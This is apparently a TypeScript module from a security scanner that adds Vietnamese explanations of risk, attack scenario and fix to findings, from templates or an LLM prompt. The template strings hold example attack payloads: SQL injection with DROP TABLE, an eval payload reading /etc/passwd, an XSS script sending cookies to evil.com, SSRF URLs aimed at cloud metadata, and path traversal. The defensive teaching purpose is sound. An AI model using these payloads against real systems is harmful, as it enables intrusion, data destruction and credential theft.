import { LLMClient } from '../../tools/llm-client';
import { SecurityFinding, ExplanationVI } from '../../types';

const EXPLANATION_TEMPLATES: Record<string, ExplanationVI> = {
  'sql-injection': {
    risk: '🔴 Lỗi SQL Injection: Code đang ghép nối trực tiếp dữ liệu từ người dùng vào câu truy vấn SQL.',
    attack_scenario: "Kẻ tấn công có thể gửi: username = \"' OR '1'='1\" để đăng nhập không cần mật khẩu, hoặc \"'; DROP TABLE users;--\" để xóa toàn bộ dữ liệu người dùng.",
    fix_rationale: "Dùng parameterized queries: db.query('SELECT * FROM users WHERE id = ?', [userId]). Chuỗi ? được thư viện database tự động escape, kẻ tấn công không thể thay đổi cấu trúc câu lệnh SQL.",
  },
  'weak-password-hash': {
    risk: '🔴 Mật khẩu được hash bằng MD5/SHA1: Đây là thuật toán hash không an toàn cho mật khẩu.',
    attack_scenario: 'MD5 và SHA1 có thể bị brute-force trong vài giây với GPU hiện đại. Nếu database bị lộ, kẻ tấn công có thể crack được mật khẩu của tất cả người dùng trong vài giờ.',
    fix_rationale: 'Dùng bcrypt với cost factor 12: const hash = await bcrypt.hash(password, 12). bcrypt có salt ngẫu nhiên và được thiết kế để chậm — khiến brute-force không khả thi về mặt kinh tế.',
  },
  'hardcoded-secret': {
    risk: '🔴 Secret/khóa bảo mật bị hard-code trong source code: Bất kỳ ai có thể đọc source code đều có thể truy cập hệ thống.',
    attack_scenario: 'Nếu repo là public, hoặc có developer nghỉ việc với quyền truy cập code, kẻ tấn công có thể tạo JWT với bất kỳ userId nào và đăng nhập như mọi user trong hệ thống.',
    fix_rationale: 'Chuyển sang environment variable: process.env.JWT_SECRET. Đảm bảo secret dài ít nhất 256 bit (32 bytes ngẫu nhiên). Không bao giờ commit secret vào git.',
  },
  'error-stack': {
    risk: '🟠 Stack trace trả về cho client: Lộ thông tin về kiến trúc nội bộ của ứng dụng.',
    attack_scenario: 'Stack trace tiết lộ: tên file, số dòng, framework đang dùng, cấu trúc thư mục. Kẻ tấn công dùng thông tin này để tìm lỗ hổng cụ thể cho framework/version đó.',
    fix_rationale: 'Trả về lỗi chung: res.status(500).json({ error: "Internal server error" }). Log chi tiết lỗi ở phía server (với correlation ID để debug), không trả về cho client.',
  },
  'eval-user-input': {
    risk: '🔴 eval() với dữ liệu từ người dùng: Đây là lỗ hổng Remote Code Execution (RCE) nghiêm trọng nhất — attacker có thể chạy code tùy ý trên server.',
    attack_scenario: "Kẻ tấn công gửi: require('child_process').execSync('cat /etc/passwd').toString() — thực thi lệnh tùy ý trên server.",
    fix_rationale: 'Không bao giờ dùng eval() với input từ người dùng. Tìm cách thay thế an toàn: JSON.parse() cho JSON, switch/map cho dynamic behavior.',
  },
  'jwt-algorithm': {
    risk: '🔴 JWT Algorithm Confusion: Server cho phép thuật toán "none" hoặc hỗn hợp RS256+HS256.',
    attack_scenario: 'Kẻ tấn công tạo JWT với header {"alg":"none"} — server chấp nhận token không có chữ ký. Hoặc dùng public key (luôn public) để tạo HS256 signature giả mạo.',
    fix_rationale: 'Luôn chỉ định chính xác MỘT thuật toán: jwt.verify(token, secret, { algorithms: ["HS256"] }). KHÔNG BAO GIỜ cho phép "none" hoặc hỗn hợp RS+HS.',
  },
  'cors-wildcard': {
    risk: '🟠 CORS được cấu hình cho phép tất cả các domain (origin: "*").',
    attack_scenario: 'Bất kỳ website nào cũng có thể gửi request từ trình duyệt của nạn nhân đến API của bạn, đọc dữ liệu nhạy cảm qua credentialed requests.',
    fix_rationale: 'Giới hạn origin: cors({ origin: process.env.ALLOWED_ORIGINS?.split(",") ?? [] }). Chỉ cho phép các domain đã biết.',
  },
  'insecure-random': {
    risk: '🟠 Sử dụng Math.random() cho mục đích bảo mật — output có thể dự đoán được.',
    attack_scenario: 'Math.random() sử dụng xorshift128+ trong V8 — chỉ cần quan sát 2-3 giá trị là có thể dự đoán toàn bộ output. Token reset password có thể bị đoán trước.',
    fix_rationale: 'Sử dụng crypto.randomUUID() hoặc crypto.randomBytes() — CSPRNG được thiết kế cho mục đích bảo mật.',
  },
  'xss': {
    risk: '🔴 Cross-Site Scripting (XSS): Dữ liệu người dùng được hiển thị không qua escape.',
    attack_scenario: 'Kẻ tấn công gửi <script>fetch("https://evil.com?cookie="+document.cookie)</script> — đánh cắp session cookie của người dùng khác.',
    fix_rationale: 'Luôn escape output: React JSX tự động escape, dùng htmlspecialchars() trong PHP, hoặc DOMPurify nếu cần HTML. Không dùng dangerouslySetInnerHTML hoặc innerHTML với input người dùng.',
  },
  'ssrf': {
    risk: '🟠 Server-Side Request Forgery (SSRF): Server fetch URL do người dùng cung cấp.',
    attack_scenario: 'Kẻ tấn công gửi URL trỏ đến internal services: http://169.254.169.254/latest/meta-data/ để đọc AWS credentials, hoặc http://localhost:6379/ để tấn công Redis.',
    fix_rationale: 'Validate URL bằng whitelist domain, chặn private IP ranges, chỉ cho phép HTTP/HTTPS scheme. Không fetch URL từ user input trực tiếp.',
  },
  'deserialization': {
    risk: '🔴 Insecure Deserialization: Deserialize dữ liệu không tin cậy có thể dẫn đến RCE.',
    attack_scenario: 'Kẻ tấn công gửi object đã được craft để khi deserialize sẽ thực thi code: pickle.loads(malicious_payload) hoặc unserialize() trong PHP.',
    fix_rationale: 'Không deserialize dữ liệu từ nguồn không tin cậy. Dùng JSON thay vì pickle/serialize. Nếu bắt buộc, validate và whitelist class trước khi deserialize.',
  },
  'missing-auth': {
    risk: '🔴 Endpoint nhạy cảm không có xác thực: Bất kỳ ai cũng có thể truy cập.',
    attack_scenario: 'Kẻ tấn công có thể gọi trực tiếp endpoint này mà không cần login để đọc/sửa/xóa dữ liệu của tất cả người dùng.',
    fix_rationale: 'Thêm middleware xác thực trước route handler: router.get("/admin/users", authMiddleware, async (req, res) => {...})',
  },
  'sensitive-data-log': {
    risk: '🟠 Dữ liệu nhạy cảm (password, token, secret) bị ghi vào log.',
    attack_scenario: 'Log thường được lưu ở nơi ít bảo mật hơn database và có thể bị truy cập bởi nhiều người hơn (DevOps, log aggregation services).',
    fix_rationale: 'Log WHAT happened, không log sensitive VALUES. Ví dụ: console.log("Login:", { email: maskEmail(email), success: true }) thay vì console.log(req.body).',
  },
  'path-traversal': {
    risk: '🟠 Path Traversal: Tên file từ người dùng có thể bị lợi dụng để truy cập file ngoài thư mục cho phép.',
    attack_scenario: "Kẻ tấn công gửi filename = '../../../etc/passwd' để đọc file hệ thống nhạy cảm.",
    fix_rationale: 'Luôn resolve và kiểm tra path: path.resolve(base, filename) phải nằm trong thư mục cho phép. Tạo random filename (UUID) thay vì dùng filename từ user.',
  },
  'no-rate-limit': {
    risk: '🟡 Auth/Login endpoint không có rate limiting — dễ bị brute force attack.',
    attack_scenario: 'Kẻ tấn công có thể thử hàng ngàn mật khẩu mỗi giây để đoán mật khẩu người dùng mà không bị chặn.',
    fix_rationale: 'Thêm rate limiting: dùng express-rate-limit hoặc tương đương. Giới hạn 5-10 lần thử / 15 phút cho login endpoint.',
  },
  'file-upload': {
    risk: '🟠 File upload không an toàn: Chấp nhận filename từ người dùng hoặc không kiểm tra file type.',
    attack_scenario: 'Kẻ tấn công upload file .php vào thư mục uploads và truy cập trực tiếp để thực thi code trên server.',
    fix_rationale: 'Validate file type bằng cả MIME type lẫn extension. Tạo random filename (UUID). Lưu file ngoài web root hoặc chặn thực thi trong thư mục uploads.',
  },
};

export class ExplanationGenerator {
  private client: LLMClient;

  constructor(client: LLMClient) {
    this.client = client;
  }

  getTemplate(ruleId: string): ExplanationVI | null {
    const lower = ruleId.toLowerCase();
    for (const [key, value] of Object.entries(EXPLANATION_TEMPLATES)) {
      if (lower.includes(key)) return { ...value };
    }
    return null;
  }

  generateBasicExplanation(finding: SecurityFinding): ExplanationVI {
    const template = this.getTemplate(finding.rule_id);
    if (template) return template;

    return {
      risk: `Phát hiện lỗ hổng bảo mật: ${finding.message}. Mức độ: ${finding.severity}.`,
      attack_scenario: `Lỗ hổng ${finding.rule_id} (${finding.cwe_id}) thuộc danh mục ${finding.category}. Cần phân tích thêm để xác định kịch bản khai thác cụ thể.`,
      fix_rationale: `Tham khảo hướng dẫn OWASP cho ${finding.category} và CVE database cho ${finding.cwe_id} để biết cách khắc phục an toàn.`,
    };
  }

  async generateLLMExplanation(finding: SecurityFinding): Promise<ExplanationVI> {
    if (!this.client.isConfigured()) {
      return this.generateBasicExplanation(finding);
    }

    const prompt = `Explain this security vulnerability to a Vietnamese developer:

Vulnerability: ${finding.rule_id}
Severity: ${finding.severity}
CWE: ${finding.cwe_id}
Category: ${finding.category}
Description: ${finding.message}
Code: ${finding.vulnerable_code || 'N/A'}

Provide explanation in JSON format:
{
  "risk": "what the risk is in Vietnamese (2-3 sentences)",
  "attack_scenario": "concrete exploitation scenario in Vietnamese (3-5 sentences)",
  "fix_rationale": "how to fix and why it works in Vietnamese (3-5 sentences)"
}`;

    try {
      const response = await this.client.analyzeWithContext(
        'You are a security educator explaining vulnerabilities to Vietnamese developers.',
        prompt,
        { temperature: 0.1, maxTokens: 1500 },
      );

      const start = response.indexOf('{');
      const end = response.lastIndexOf('}');
      if (start >= 0 && end > start) {
        const parsed = JSON.parse(response.slice(start, end + 1));
        return {
          risk: parsed.risk || this.generateBasicExplanation(finding).risk,
          attack_scenario: parsed.attack_scenario || this.generateBasicExplanation(finding).attack_scenario,
          fix_rationale: parsed.fix_rationale || this.generateBasicExplanation(finding).fix_rationale,
        };
      }
    } catch {
      // Fall through to basic explanation
    }

    return this.generateBasicExplanation(finding);
  }

  enrichFindings(findings: SecurityFinding[]): SecurityFinding[] {
    return findings.map((f) => {
      const template = this.getTemplate(f.rule_id);
      if (template) {
        f.explanation_vi = template;
      } else if (!f.explanation_vi.risk || f.explanation_vi.risk.startsWith('Phát hiện lỗ hổng bảo mật bởi rule:')) {
        f.explanation_vi = this.generateBasicExplanation(f);
      }
      return f;
    });
  }
}
